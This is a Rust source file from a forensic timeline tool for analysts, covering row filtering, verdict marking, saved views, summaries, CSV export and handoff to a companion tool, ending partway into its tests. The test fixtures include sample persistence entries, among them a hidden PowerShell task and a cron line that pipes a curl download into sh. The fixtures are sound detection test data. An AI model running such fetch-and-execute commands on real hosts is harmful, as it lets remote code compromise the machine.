//! The work of an analyst on a case, from the command line: the rows a
//! filter lets through, the marks and notes, the views kept in the case, the
//! figures of the overview and the way on to agentc00pr. What the window does
//! with a case, without the window: both go through what is here and in
//! [`crate::rows`].

use std::path::{Path, PathBuf};

use crate::case::{Case, Change, Kept};
use crate::errors::FaramirError;
use crate::hunt::Hunt;
use crate::rows::{self, col, Filter, SavedView, Timeline};

/// The keys of the case file the views and the notes of the analyst are kept under.
pub const KEY_VIEWS: &str = "views";
pub const KEY_NOTES: &str = "notes";

/// What narrows the rows, as the command line gives it.
#[derive(Debug, Clone, Default)]
pub struct Asked {
    /// `--filter`, each a part of [`rows::FILTER_PARTS`].
    pub filters: Vec<String>,
    /// `--search`: words that must all be in the row.
    pub search: Option<String>,
    /// `--view`: a view of the case, or one every case has.
    pub view: Option<String>,
    /// `--by-score`: highest score first, not by time.
    pub by_score: bool,
}

impl Asked {
    /// Whether anything narrows the rows (the order alone does not).
    pub fn narrows(&self) -> bool {
        !self.filters.is_empty() || self.search.is_some() || self.view.is_some()
    }
}

/// The case at `given` (`x` and `x.faramir` are the same case).
pub fn case_of(given: &Path) -> Result<(PathBuf, Case), FaramirError> {
    let path = Case::file_for(given);
    says_it_is_a_case(&path)?;
    let case = Case::load(&path)?;
    Ok((path, case))
}

/// What the work of an analyst is on: a case (`--case`), or a timeline that
/// was written without one (`--timeline`). Both have rows to narrow and to
/// mark, and both keep views, notes and the way on to agentc00pr: a case in
/// its file, a timeline in the one file next to it (see [`crate::statefile`]).
#[derive(Debug, Clone)]
pub struct Subject {
    /// The case file as it was given (`x.faramir`), when the work is on a case.
    pub case_path: Option<PathBuf>,
    /// The timeline: the one of the case, or the one given.
    pub timeline_path: PathBuf,
    /// The case, or what is kept of the timeline (a case with no evidence:
    /// empty when nothing is kept of it yet).
    pub case: Case,
}

impl Subject {
    /// The case at `given`.
    pub fn of_case(given: &Path) -> Result<Subject, FaramirError> {
        let (path, case) = case_of(given)?;
        Ok(Subject { timeline_path: case.timeline_path(&path), case_path: Some(path), case })
    }

    /// The timeline at `csv`, and what is kept of it. It must be a faramir
    /// timeline (its first line the 19 columns).
    pub fn of_timeline(csv: &Path) -> Result<Subject, FaramirError> {
        match Subject::of_timeline_rows(csv)? {
            (_, Some(e)) => Err(e),
            (subject, None) => Ok(subject),
        }
    }

    /// The timeline at `csv` for work that needs its rows only (`--rows`,
    /// `--mark`, `--summary`, `--export`, `--why`): when what is kept of it
    /// cannot be read (a file next to it that is damaged, or is of another
    /// timeline), the rows are still there to work on. The error is given
    /// back to be said, and the subject then has nothing kept.
    pub fn of_timeline_rows(csv: &Path) -> Result<(Subject, Option<FaramirError>), FaramirError> {
        Timeline::check_header(csv).map_err(|e| FaramirError::CaseUnreadable(format!("--timeline {e}")))?;
        let kept = crate::statefile::Store::of_timeline(csv).and_then(|store| match store.read()? {
            Some(loaded) => Case::from_text(&loaded.text, &loaded.from).map(Some),
            None => Ok(None),
        });
        let (case, error) = match kept {
            Ok(case) => (case, None),
            Err(e) => (None, Some(e)),
        };
        let case = case.unwrap_or_else(|| Case {
            name: crate::statefile::base_of(&crate::statefile::name_of(csv)).to_string(),
            timeline: csv.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default(),
            ..Default::default()
        });
        Ok((Subject { case_path: None, timeline_path: csv.to_path_buf(), case }, error))
    }

    /// Whose object the views, the notes and the like are kept in.
    pub fn kept(&self) -> Kept<'_> {
        match &self.case_path {
            Some(path) => Kept::Case(path),
            None => Kept::Timeline(&self.timeline_path),
        }
    }

    /// The same subject, read again (something was kept in it).
    pub fn again(&self) -> Result<Subject, FaramirError> {
        match &self.case_path {
            Some(path) => Subject::of_case(path),
            None => Subject::of_timeline(&self.timeline_path),
        }
    }

    /// Its timeline, read.
    pub fn timeline(&self) -> Result<Timeline, FaramirError> {
        match &self.case_path {
            Some(path) => timeline_of(path, &self.case).map(|(_, t)| t),
            None => {
                let timeline = Timeline::load(&self.timeline_path).map_err(|e| FaramirError::CaseUnreadable(format!("the timeline: {e}")))?;
                if let Some(said) = rows::odd_rows_said(timeline.odd_rows) {
                    eprintln!("{}", FaramirError::CaseTimelineRowsOdd(format!("{}: {said}", self.timeline_path.display())));
                }
                Ok(timeline)
            }
        }
    }
}

/// A file that is JSON and has no `faramir_case` in it is not a case: `{}`,
/// or the file of another tool that happens to end in `.faramir`. Every key
/// of a case has a default, so reading it alone would take such a file for
/// an empty case. (A file that is not there, or is not JSON, is said by
/// [`Case::load`].)
pub fn says_it_is_a_case(path: &Path) -> Result<(), FaramirError> {
    let Ok(Some(loaded)) = crate::statefile::Store::of_case(path).read() else { return Ok(()) };
    match crate::statefile::Object::parse(&loaded.text) {
        Ok(object) if !object.keys().any(|k| k == crate::statefile::CASE_MARK) => {
            Err(FaramirError::CaseUnreadable(format!("{}: not a faramir case (it has no \"faramir_case\" in it); a case is the file `faramir --case` writes", loaded.from.display())))
        }
        _ => Ok(()),
    }
}

/// The timeline of a case, read.
pub fn timeline_of(case_path: &Path, case: &Case) -> Result<(PathBuf, Timeline), FaramirError> {
    let path = case.timeline_path(case_path);
    if !path.is_file() {
        return Err(FaramirError::CaseUnreadable(format!("{}: the case has no timeline yet (its evidence has not been read: run `faramir --case` on it first)", path.display())));
    }
    let timeline = Timeline::load(&path).map_err(|e| FaramirError::CaseUnreadable(format!("the timeline of the case: {e}")))?;
    // (lines that are not whole are read all the same, and said: what is printed of them may miss a column)
    if let Some(said) = rows::odd_rows_said(timeline.odd_rows) {
        eprintln!("{}", FaramirError::CaseTimelineRowsOdd(format!("{}: {said}", path.display())));
    }
    Ok((path, timeline))
}

/// The row of a timeline that has this number: the one `--rows` writes
/// beside it, 1 for the first row under the header. `--why`, `--mark` and
/// `--live-remove` name a row by it.
pub fn row_numbered(timeline: &Timeline, number: usize) -> Option<&rows::Row> {
    number.checked_sub(1).and_then(|n| timeline.rows.get(n))
}

/// The views the analyst kept in the case.
pub fn saved_views(case: &Case) -> Vec<SavedView> {
    read_views(case.other.get(KEY_VIEWS).and_then(|v| v.get("saved"))).0
}

/// The views kept in a case, read one by one: one that this faramir cannot
/// read (another version wrote it) does not take the others with it, and is
/// kept as it is to be written back.
pub fn read_views(saved: Option<&serde_json::Value>) -> (Vec<SavedView>, Vec<serde_json::Value>) {
    let (mut views, mut unread) = (Vec::new(), Vec::new());
    match saved {
        Some(serde_json::Value::Array(all)) => {
            for v in all {
                match serde_json::from_value::<SavedView>(v.clone()) {
                    Ok(view) => views.push(view),
                    Err(_) => unread.push(v.clone()),
                }
            }
        }
        Some(serde_json::Value::Null) | None => {}
        Some(other) => unread.push(other.clone()),
    }
    (views, unread)
}

/// The views as they are written to the case: those read, and after them
/// the ones that could not be read, untouched.
pub fn views_to_write(views: &[SavedView], unread: &[serde_json::Value]) -> serde_json::Value {
    let mut all: Vec<serde_json::Value> = views.iter().filter_map(|v| serde_json::to_value(v).ok()).collect();
    all.extend(unread.iter().cloned());
    serde_json::Value::Array(all)
}

/// A change of the views kept: `edit` is given the list as it is in the file
/// at the writing (a view another window or command kept since this one read
/// the case is in it) and changes it. The `saved` list of the `views` key is
/// written; whatever else that key holds, and a view this faramir cannot
/// read, stay as they are.
pub fn views_edit<'a>(edit: impl Fn(&mut Vec<SavedView>) + Send + 'a) -> Change<'a> {
    Change::Edit(
        KEY_VIEWS,
        Box::new(move |now| {
            let mut whole = match now {
                Some(serde_json::Value::Object(o)) => o,
                _ => serde_json::Map::new(),
            };
            let (mut views, unread) = read_views(whole.get("saved"));
            edit(&mut views);
            whole.insert("saved".to_string(), views_to_write(&views, &unread));
            serde_json::Value::Object(whole)
        }),
    )
}

/// The filter and the order the command line asks for: the view named, then
/// each `--filter` on top of it, then the words searched for.
pub fn narrowing(asked: &Asked, case: &Case) -> Result<(Filter, bool), FaramirError> {
    let (mut filter, mut by_score) = (Filter::default(), asked.by_score);
    if let Some(name) = &asked.view {
        let saved = saved_views(case);
        let builtin = rows::builtin_views();
        let found = saved.iter().chain(builtin.iter()).find(|v| v.name.eq_ignore_ascii_case(name.trim()));
        match found {
            Some(v) => {
                filter = v.filter.clone();
                by_score |= v.by_score;
            }
            None => {
                let names: Vec<String> = saved.iter().chain(builtin.iter()).map(|v| format!("\"{}\"", v.name)).collect();
                return Err(FaramirError::CaseViewNotFound(format!("{name}. The views of this case: {}", names.join(", "))));
            }
        }
    }
    for part in &asked.filters {
        filter.set(part).map_err(|e| FaramirError::CaseFilterInvalid(e.replacen("--ui-filter ", "--filter ", 1)))?;
    }
    if let Some(words) = &asked.search {
        filter.text = words.trim().to_string();
    }
    Ok((filter, by_score))
}

/// The rows a filter lets through, in the order of the timeline or by what
/// the hunt said and the score, as the window puts them.
pub fn shown(timeline: &Timeline, filter: &Filter, by_score: bool) -> Vec<u32> {
    let mut shown = filter.apply(timeline);
    if by_score {
        let rows = &timeline.rows;
        shown.sort_by(|&a, &b| {
            let (ra, rb) = (&rows[a as usize], &rows[b as usize]);
            (rb.hunt, rb.score).cmp(&(ra.hunt, ra.score)).then(a.cmp(&b))
        });
    }
    shown
}

fn full_time(secs: i64) -> String {
    chrono::DateTime::from_timestamp(secs, 0).map(|d| d.format("%Y-%m-%d %H:%M:%S").to_string()).unwrap_or_default()
}

/// A filter as the parts `--filter` takes: given back to `--filter` one by
/// one they make the same filter. The words searched for are not a part:
/// they are `--search`.
pub fn filter_parts(f: &Filter) -> Vec<String> {
    let mut parts = Vec::new();
    let mut push = |key: &str, value: &Option<String>| {
        if let Some(v) = value {
            parts.push(format!("{key}={v}"));
        }
    };
    push("host", &f.host);
    push("technique", &f.technique);
    push("found", &f.found);
    push("user", &f.user);
    push("system", &f.system);
    for (slot, name) in ["habitual", "baseline", "not-evaluated", "candidate", "significant"].iter().enumerate() {
        if f.states[slot] {
            parts.push(format!("hunt={name}"));
        }
    }
    if let Some((lo, hi)) = f.score {
        parts.push(if hi >= 100 { format!("score={lo}") } else { format!("score={lo}-{hi}") });
    }
    if let Some(part) = f.hosts_part() {
        parts.push(part);
    }
    if let Some((d, h)) = f.hour {
        parts.push(format!("hour={},{h:02}", rows::DAYS[(d as usize).min(6)].to_ascii_lowercase()));
    }
    for h in &f.holds {
        parts.push(format!("{}={}:{}", if h.without { "not-contains" } else { "contains" }, h.column, h.text));
    }
    if let Some(t) = f.from {
        parts.push(format!("from={}", full_time(t)));
    }
    if let Some(t) = f.to {
        parts.push(format!("to={}", full_time(t)));
    }
    for h in &f.without_hosts {
        parts.push(format!("not-host={h}"));
    }
    for t in &f.without_techniques {
        parts.push(format!("not-technique={t}"));
    }
    if f.marked {
        parts.push("marked".to_string());
    }
    if f.gone {
        parts.push("gone".to_string());
    }
    parts
}

/// What a filter and an order ask for, in a line: the options that ask it.
pub fn asked_said(f: &Filter, by_score: bool) -> String {
    let mut said: Vec<String> = filter_parts(f).iter().map(|p| if p.contains(' ') { format!("--filter \"{p}\"") } else { format!("--filter {p}") }).collect();
    if !f.text.is_empty() {
        said.push(format!("--search \"{}\"", f.text));
    }
    if by_score {
        said.push("--by-score".to_string());
    }
    if said.is_empty() {
        "every row, in the order of time".to_string()
    } else {
        said.join(" ")
    }
}

fn thousands(n: usize) -> String {
    let digits = n.to_string();
    let mut out = String::new();
    for (i, c) in digits.chars().enumerate() {
        if i > 0 && (digits.len() - i).is_multiple_of(3) {
            out.push(',');
        }
        out.push(c);
    }
    out
}

fn state_word(h: Hunt) -> &'static str {
    match h {
        Hunt::Significant => "significant",
        Hunt::Candidate => "candidate",
        Hunt::Habitual => "habitual",
        Hunt::Baseline => "baseline",
        Hunt::NotEvaluated => "not_evaluated",
        Hunt::None => "-",
    }
}

/// A cell of a table: one line, cut at `most` characters.
fn cell(text: &str, most: usize) -> String {
    let flat: String = text.chars().map(|c| if c.is_control() { ' ' } else { c }).collect();
    if flat.chars().count() > most {
        let mut cut: String = flat.chars().take(most.saturating_sub(1)).collect();
        cut.push('…');
        cut
    } else {
        flat
    }
}

/// `--rows`: the rows as a table, each with its number in the timeline (the
/// one `--why`, `--mark` and `--live-remove` take). The command is whole,
/// last on the line.
pub fn rows_table(timeline: &Timeline, shown: &[u32]) -> String {
    let widths = |pick: &dyn Fn(&rows::Row) -> usize, least: usize, most: usize| shown.iter().map(|&i| pick(&timeline.rows[i as usize])).max().unwrap_or(0).clamp(least, most);
    let host_w = widths(&|r| r.cols[col::HOST].chars().count(), 4, 24);
    let tech_w = widths(&|r| r.technique.chars().count(), 9, 30);
    let user_w = widths(&|r| r.user().chars().count(), 4, 20);
    let found_w = widths(&|r| r.cols[col::STATE].chars().count(), 5, 14);
    let row_w = timeline.rows.len().to_string().len().max(3);
    let mut out = format!(
        "{:>row_w$}  {:<19}  {:<host_w$}  {:<13}  {:>5}  {:<tech_w$}  {:<found_w$}  {:<user_w$}  {:<10}  COMMAND\n",
        "ROW", "TIME (UTC)", "HOST", "HUNT", "SCORE", "TECHNIQUE", "STATE", "USER", "VERDICT"
    );
    for &i in shown {
        let r = &timeline.rows[i as usize];
        let verdict = if r.cols[col::VERDICT].is_empty() && !r.cols[col::NOTES].is_empty() { "note" } else { r.cols[col::VERDICT].as_str() };
        out.push_str(&format!(
            "{:>row_w$}  {:<19}  {:<host_w$}  {:<13}  {:>5}  {:<tech_w$}  {:<found_w$}  {:<user_w$}  {:<10}  {}\n",
            i + 1,
            r.when(19),
            cell(&r.cols[col::HOST], host_w),
            state_word(r.hunt),
            r.score,
            cell(&r.technique, tech_w),
            cell(&r.cols[col::STATE], found_w),
            cell(r.user(), user_w),
            verdict,
            cell(&r.cols[col::COMMAND], usize::MAX)
        ));
    }
    out.push_str(&format!("{} of {} row(s)\n", thousands(shown.len()), thousands(timeline.rows.len())));
    out
}

/// `--export`: the rows as a CSV, as faramir writes a timeline (the same 19
/// columns, so it opens with `--ui-timeline` and is taken by `--carry-marks`).
pub fn export(timeline: &Timeline, shown: &[u32], to: &Path) -> Result<String, FaramirError> {
    use std::io::Write;
    let failed = |e: std::io::Error| FaramirError::CaseWriteFailed(format!("{}: {e}", to.display()));
    let mut w = std::io::BufWriter::new(std::fs::File::create(to).map_err(failed)?);
    writeln!(w, "{}", crate::csv_out::HEADER).map_err(failed)?;
    for &i in shown {
        writeln!(w, "{}", timeline.line(i as usize)).map_err(failed)?;
    }
    w.flush().map_err(failed)?;
    if shown.is_empty() {
        return Ok(format!("No row matches what is asked: {} was written with the header alone (0 of {} row(s))\n", to.display(), thousands(timeline.rows.len())));
    }
    Ok(format!("{} of {} row(s) written to {}\n", thousands(shown.len()), thousands(timeline.rows.len()), to.display()))
}

/// The rows `--mark` names: numbers and spans of the timeline (`3,7,10-12`;
/// 1 is the first row under the header), or `shown` for the rows the filter
/// lets through. As places in the timeline, each once, in order.
pub fn rows_named(spec: &str, rows: usize, shown: Option<&[u32]>) -> Result<Vec<usize>, FaramirError> {
    let invalid = |why: String| FaramirError::CaseMarkInvalid(format!("--mark {spec}: {why}. Rows are named by their number in the timeline, as --rows writes it (`3`, `3,7,10-12`), or `shown` for the rows --filter, --search or --view let through"));
    if spec.trim().eq_ignore_ascii_case("shown") {
        return match shown {
            Some(s) if !s.is_empty() => Ok(s.iter().map(|&i| i as usize).collect()),
            Some(_) => Err(invalid("no row matches what is asked".to_string())),
            None => Err(invalid("`shown` needs something that narrows the rows (--filter, --search or --view)".to_string())),
        };
    }
    let mut out: Vec<usize> = Vec::new();
    for piece in spec.split(',').map(str::trim).filter(|p| !p.is_empty()) {
        let (first, last) = piece.split_once('-').unwrap_or((piece, piece));
        let (Ok(first), Ok(last)) = (first.trim().parse::<usize>(), last.trim().parse::<usize>()) else { return Err(invalid(format!("`{piece}` is not a row number"))) };
        if first == 0 || last < first {
            return Err(invalid(format!("`{piece}` is not a span of rows (1 is the first row)")));
        }
        if last > rows {
            return Err(invalid(format!("the timeline has {rows} row(s) and no row {last}")));
        }
        out.extend((first - 1)..last);
    }
    if out.is_empty() {
        return Err(invalid("no row is named".to_string()));
    }
    out.sort_unstable();
    out.dedup();
    Ok(out)
}

/// What `--verdict` and `--note` say of the rows `--mark` names, checked
/// before anything is written: the verdict as it is kept (empty: taken off;
/// None: the rows keep theirs). One of the two must be given.
pub fn verdict_asked(verdict: Option<&str>, note: Option<&str>) -> Result<Option<String>, FaramirError> {
    let verdict = match verdict.map(|v| v.trim().to_ascii_lowercase()) {
        None => None,
        Some(v) if v == "none" => Some(String::new()),
        Some(v) if rows::VERDICTS.contains(&v.as_str()) => Some(v),
        Some(v) => return Err(FaramirError::CaseMarkInvalid(format!("--verdict {v}: a verdict is {}, or none to take it off", rows::VERDICTS.join(", ")))),
    };
    if verdict.is_none() && note.is_none() {
        return Err(FaramirError::CaseMarkInvalid("--mark says which rows: say what of them with --verdict (suspicious, confirmed, benign, none) or --note TEXT, or both".to_string()));
    }
    Ok(verdict)
}

/// `--mark`: the verdict and the note of the analyst on these rows, written
/// to the timeline of the case. `verdict`: one of [`rows::VERDICTS`], or
/// `none` to take it off; not given, the row keeps the one it has. `note`:
/// the text (empty takes it off); not given, the row keeps its note.
pub fn mark(timeline: &mut Timeline, timeline_path: &Path, which: &[usize], verdict: Option<&str>, note: Option<&str>) -> Result<String, FaramirError> {
    let verdict = verdict_asked(verdict, note)?;
    for &i in which {
        let Some(r) = timeline.rows.get(i) else { return Err(FaramirError::CaseMarkInvalid(format!("the timeline has no row {}", i + 1))) };
        let v = verdict.clone().unwrap_or_else(|| r.cols[col::VERDICT].clone());
        let n = note.map(str::to_string).unwrap_or_else(|| r.cols[col::NOTES].clone());
        timeline.mark(i, &v, &n);
    }
    timeline.save(timeline_path).map_err(|e| FaramirError::CaseWriteFailed(format!("{}: {e}", timeline_path.display())))?;
    let mut said = Vec::new();
    match verdict.as_deref() {
        Some("") => said.push("verdict taken off".to_string()),
        Some(v) => said.push(format!("marked {v}")),
        None => {}
    }
    match note {
        Some("") => said.push("note taken off".to_string()),
        Some(_) => said.push("note written".to_string()),
        None => {}
    }
    Ok(format!("{} row(s): {}. Kept in {}\n", thousands(which.len()), said.join(", "), timeline_path.display()))
}

/// `--notes`: the notes of the case.
pub fn notes(case: &Case) -> String {
    match case.other.get(KEY_NOTES).and_then(|v| v.as_str()).filter(|t| !t.trim().is_empty()) {
        Some(text) => format!("{}\n", text.trim_end()),
        None => "The case has no notes. --set-notes TEXT writes them.\n".to_string(),
    }
}

/// `--set-notes`: the notes of the case, written (an empty text takes them off).
pub fn set_notes(kept: Kept, text: &str) -> Result<String, FaramirError> {
    let text = text.trim_end();
    let value = if text.is_empty() { serde_json::Value::Null } else { serde_json::Value::String(text.to_string()) };
    crate::case::keep(kept, &[Change::Set(KEY_NOTES, value)])?;
    Ok(if text.is_empty() { "The notes of the case were taken off.\n".to_string() } else { format!("Notes kept in the case ({} character(s)).\n", text.chars().count()) })
}

/// `--views`: the views every case has and the ones kept in this one, each
/// with the options that ask the same.
pub fn views_text(case: &Case) -> String {
    let mut out = String::from("Views every case has\n");
    for v in rows::builtin_views() {
        out.push_str(&format!("  {:<30}  {}\n", format!("\"{}\"", v.name), asked_said(&v.filter, v.by_score)));
    }
    let saved = saved_views(case);
    out.push_str("\nViews kept in this case\n");
    if saved.is_empty() {
        out.push_str("  (none: --save-view NAME keeps what --filter, --search and --by-score ask for)\n");
    }
    for v in &saved {
        out.push_str(&format!("  {:<30}  {}\n", format!("\"{}\"", v.name), asked_said(&v.filter, v.by_score)));
    }
    out.push_str("\n--view NAME narrows --rows, --export, --summary, --mark shown and --to-agentc00pr by one of them.\n");
    out
}

/// `--save-view NAME`: what is asked for, kept in the case under a name (a
/// view of that name is replaced).
pub fn save_view(kept: Kept, case: &Case, name: &str, filter: Filter, by_score: bool) -> Result<String, FaramirError> {
    let name = view_name(name)?;
    let replaced = saved_views(case).iter().any(|v| v.name == name);
    let said = asked_said(&filter, by_score);
    let view = SavedView { name: name.clone(), filter, by_score, ..Default::default() };
    crate::case::keep(kept, &[views_edit(|views| {
        views.retain(|v| v.name != view.name);
        views.push(view.clone());
    })])?;
    Ok(format!("View \"{name}\" {} in the case: {said}\n", if replaced { "replaced" } else { "kept" }))
}

/// The name `--save-view` keeps a view under, checked before anything is
/// written: it cannot be empty.
pub fn view_name(name: &str) -> Result<String, FaramirError> {
    let name = name.trim();
    if name.is_empty() {
        return Err(FaramirError::CaseViewNotFound("\"\" (--save-view was given an empty name: a view is kept under a name, as in --save-view \"night logons\")".to_string()));
    }
    Ok(name.to_string())
}

/// Where the view `--delete-view` names is among the views kept in the case,
/// checked before anything is written.
pub fn view_kept(case: &Case, name: &str) -> Result<usize, FaramirError> {
    let views = saved_views(case);
    views.iter().position(|v| v.name.eq_ignore_ascii_case(name.trim())).ok_or_else(|| {
        let names: Vec<String> = views.iter().map(|v| format!("\"{}\"", v.name)).collect();
        FaramirError::CaseViewNotFound(format!("{name}. The views kept in this case: {}", if names.is_empty() { "none".to_string() } else { names.join(", ") }))
    })
}

/// `--delete-view NAME`: a view of the case, forgotten.
pub fn delete_view(kept: Kept, case: &Case, name: &str) -> Result<String, FaramirError> {
    let at = view_kept(case, name)?;
    let gone = saved_views(case).remove(at);
    crate::case::keep(kept, &[views_edit(|views| views.retain(|v| v.name != gone.name))])?;
    Ok(format!("View \"{}\" forgotten.\n", gone.name))
}

/// Rows, the flagged among them and the significant among those, by a name.
fn tally<'a>(timeline: &'a Timeline, shown: &[u32], name: impl Fn(&'a rows::Row) -> &'a str) -> Vec<(&'a str, [usize; 3])> {
    let mut m: std::collections::HashMap<&str, [usize; 3]> = std::collections::HashMap::new();
    for &i in shown {
        let r = &timeline.rows[i as usize];
        let n = m.entry(name(r)).or_default();
        n[0] += 1;
        n[1] += r.hunt.is_flagged() as usize;
        n[2] += (r.hunt == Hunt::Significant) as usize;
    }
    let mut out: Vec<(&str, [usize; 3])> = m.into_iter().collect();
    out.sort_by(|a, b| b.1[1].cmp(&a.1[1]).then(b.1[0].cmp(&a.1[0])).then(a.0.cmp(b.0)));
    out
}

fn tally_text(out: &mut String, title: &str, rows: &[(&str, [usize; 3])], most: usize) {
    let w = rows.iter().take(most).map(|r| r.0.chars().count()).max().unwrap_or(0).clamp(title.len(), 44);
    out.push_str(&format!("\n{title:<w$}  {:>8}  {:>8}  {:>11}\n", "ROWS", "FLAGGED", "SIGNIFICANT"));
    for (name, n) in rows.iter().take(most) {
        out.push_str(&format!("{:<w$}  {:>8}  {:>8}  {:>11}\n", cell(if name.is_empty() { "(none)" } else { name }, w), thousands(n[0]), thousands(n[1]), thousands(n[2])));
    }
    if rows.len() > most {
        out.push_str(&format!("… and {} more\n", thousands(rows.len() - most)));
    }
}

/// `--summary`: the figures the overview, the chronicle and the explorer of
/// the window draw, of the rows shown: by what the hunt said, by host, by
/// technique, by how the entry was found, by user, by score and by day.
pub fn summary(name: &str, timeline: &Timeline, shown: &[u32], asked: Option<&str>) -> String {
    let rows_of = |i: &u32| &timeline.rows[*i as usize];
    let mut out = format!("Case {name}: {} row(s), {} host(s)", thousands(timeline.rows.len()), thousands(timeline.hosts.len()));
    if let Some((a, b)) = timeline.span {
        out.push_str(&format!(", {} to {} (UTC)", rows::format_time(a, false), rows::format_time(b, false)));
    }
    out.push('\n');
    if let Some(asked) = asked {
        out.push_str(&format!("Narrowed by {asked}: {} row(s)\n", thousands(shown.len())));
    }
    let count = |h: Hunt| shown.iter().map(rows_of).filter(|r| r.hunt == h).count();
    let none = shown.iter().map(rows_of).filter(|r| matches!(r.hunt, Hunt::NotEvaluated | Hunt::None)).count();
    out.push_str(&format!(
        "\nHunt: significant {} · candidate {} · habitual {} · baseline {} · not evaluated {}\n",
        thousands(count(Hunt::Significant)),
        thousands(count(Hunt::Candidate)),
        thousands(count(Hunt::Habitual)),
        thousands(count(Hunt::Baseline)),
        thousands(none)
    ));
    let verdict = |v: &str| shown.iter().map(rows_of).filter(|r| r.cols[col::VERDICT] == v).count();
    let marked = shown.iter().map(rows_of).filter(|r| r.is_marked()).count();
    let noted = shown.iter().map(rows_of).filter(|r| r.cols[col::VERDICT].is_empty() && !r.cols[col::NOTES].is_empty()).count();
    out.push_str(&format!("Marked by the analyst: {} (suspicious {}, confirmed {}, benign {}, a note only {})\n", thousands(marked), verdict("suspicious"), verdict("confirmed"), verdict("benign"), noted));

    tally_text(&mut out, "HOST", &tally(timeline, shown, |r| r.cols[col::HOST].as_str()), 40);
    tally_text(&mut out, "TECHNIQUE", &tally(timeline, shown, |r| r.technique.as_str()), 60);
    tally_text(&mut out, "STATE (how it was found)", &tally(timeline, shown, |r| r.cols[col::STATE].as_str()), 20);
    tally_text(&mut out, "USER", &tally(timeline, shown, |r| r.user()), 15);

    let mut bands = [0usize; 10];
    for r in shown.iter().map(rows_of).filter(|r| r.score > 0) {
        bands[((r.score as usize - 1) / 10).min(9)] += 1;
    }
    out.push_str("\nSCORE      ROWS\n");
    for (i, n) in bands.iter().enumerate().filter(|(_, n)| **n > 0) {
        out.push_str(&format!("{:<9}  {:>4}\n", format!("{}-{}", i * 10 + 1, i * 10 + 10), thousands(*n)));
    }
    if bands.iter().all(|n| *n == 0) {
        out.push_str("(no row has a score)\n");
    }

    // the days: the ones with most flagged rows, which is where a chronicle is read first
    let mut days: std::collections::BTreeMap<&str, [usize; 3]> = std::collections::BTreeMap::new();
    let mut undated = 0usize;
    for r in shown.iter().map(rows_of) {
        match (r.time, r.cols[col::TIME].get(..10)) {
            (Some(_), Some(day)) => {
                let n = days.entry(day).or_default();
                n[0] += 1;
                n[1] += r.hunt.is_flagged() as usize;
                n[2] += (r.hunt == Hunt::Significant) as usize;
            }
            _ => undated += 1,
        }
    }
    let mut busiest: Vec<(&str, [usize; 3])> = days.into_iter().filter(|d| d.1[1] > 0).collect();
    busiest.sort_by(|a, b| b.1[1].cmp(&a.1[1]).then(a.0.cmp(b.0)));
    let known = busiest.len();
    busiest.truncate(15);
    busiest.sort_by(|a, b| a.0.cmp(b.0));
    if !busiest.is_empty() {
        out.push_str(&format!("\n{:<10}  {:>8}  {:>8}  {:>11}\n", "DAY (UTC)", "ROWS", "FLAGGED", "SIGNIFICANT"));
        for (day, n) in &busiest {
            out.push_str(&format!("{day:<10}  {:>8}  {:>8}  {:>11}\n", thousands(n[0]), thousands(n[1]), thousands(n[2])));
        }
        if known > busiest.len() {
            out.push_str(&format!("(the {} days with most flagged rows, of {known} that have any)\n", busiest.len()));
        }
    }
    if undated > 0 {
        out.push_str(&format!("{} row(s) have no date\n", thousands(undated)));
    }
    out
}

/// `--to-agentc00pr FOLDER`: the timeline of the case goes into the case of
/// agentc00pr in that folder (made when it is not one yet, under `name` or
/// the name of the folder) and agentc00pr's window opens on it, on the rows
/// shown when something narrows them. The case of faramir remembers it.
pub fn to_agent(kept: Kept, timeline_path: &Path, timeline: &Timeline, shown: Option<&[u32]>, folder: &str, name: Option<&str>) -> Result<String, FaramirError> {
    use crate::agentlink as link;
    let failed = FaramirError::CaseAgentFailed;
    let exe = link::find_agentc00pr().ok_or_else(|| failed("agentc00pr was not found next to faramir nor on the PATH (AGENTC00PR_EXE names it otherwise)".to_string()))?;
    let folder = crate::case::absolute(folder);
    let new_name = if link::is_case_folder(&folder) {
        None
    } else {
        let given = name.map(str::trim).filter(|n| !n.is_empty()).map(str::to_string);
        Some(given.or_else(|| Path::new(&folder).file_name().map(|n| n.to_string_lossy().to_string())).ok_or_else(|| failed(format!("{folder}: a new case needs a name (--agentc00pr-name)")))?)
    };
    let mut events: Vec<String> = Vec::new();
    let mut left = String::new();
    if let Some(shown) = shown {
        for e in shown.iter().filter_map(|&i| link::event_of_row(&timeline.rows[i as usize])) {
            if !events.contains(&e) {
                events.push(e);
            }
        }
        if events.is_empty() {
            return Err(failed("no row with a host matches what is asked: there is nothing to show in agentc00pr".to_string()));
        }
        if events.len() > link::MOST_ROWS {
            left = format!(" (the first {} of {} rows: agentc00pr is shown that many at once)", link::MOST_ROWS, events.len());
            events.truncate(link::MOST_ROWS);
        }
    }
    let file = crate::case::absolute(&timeline_path.to_string_lossy());
    let (folder, said) = link::take(&exe, &folder, new_name.as_deref(), &[file], &events).map_err(failed)?;
    crate::case::keep(kept, &[Change::Fields(link::LINK_KEY, vec![("case", serde_json::json!(folder))])])?;
    Ok(format!("{said}{left}\n"))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn timeline() -> Timeline {
        Timeline::from_rows(vec![
            rows::Row::from_fields("2026-10-26 09:00:00.000", "WS01", "windows:persistence:registry_run_key", "C:\\Program Files\\App\\app.exe", "habitual", "0"),
            rows::Row::from_fields("2026-10-27 02:10:00.000", "WS01", "windows:persistence:scheduled_task", "powershell -w hidden -File C:\\Users\\Public\\a.ps1", "significant", "66"),
            rows::Row::from_fields("2026-10-27 02:10:30.000", "SRV02", "windows:persistence:windows_service", "C:\\ProgramData\\x\\svc.exe", "candidate", "33"),
            rows::Row::from_fields("", "SRV02", "linux:persistence:cron", "* * * * * curl http://198.51.100.7/a | sh", "candidate", "29"),
        ])
    }

    fn case_in(dir: &Path) -> (PathBuf, Case) {
        let path = dir.join("lab.faramir");
        std::fs::write(&path, r#"{"faramir_case": 1, "name": "lab", "timeline": "lab.csv", "evidence": []}"#).unwrap();
        timeline().save(&dir.join("lab.csv")).unwrap();
        case_of(&dir.join("lab")).unwrap()
    }

    fn scratch(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("faramir-casework-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn asked(filters: &[&str]) -> Asked {
        Asked { filters: filters.iter().map(|s| s.to_string()).collect(), ..Default::default() }
    }

    #[test]
    fn the_rows_are_narrowed_as_the_window_narrows_them() {
